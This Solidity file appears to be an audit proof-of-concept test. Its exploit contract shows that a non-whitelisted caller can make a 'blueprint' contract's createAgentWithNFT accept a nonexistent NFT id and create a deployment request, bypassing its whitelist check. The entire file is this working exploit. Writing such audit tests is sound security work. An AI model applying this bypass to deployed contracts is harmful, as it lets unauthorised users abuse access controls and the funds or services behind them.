// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        assertFalse(blueprint.isWhitelistUser(address(this)), "caller is whitelisted");

        bytes32 pid = keccak256("exhibit.nonexistent.token");
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            type(uint256).max
        );

        uint256 beforeTotal = blueprint.totalDeploymentRequest();
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertGt(blueprint.totalDeploymentRequest(), beforeTotal, "no deployment request created");
    }
}
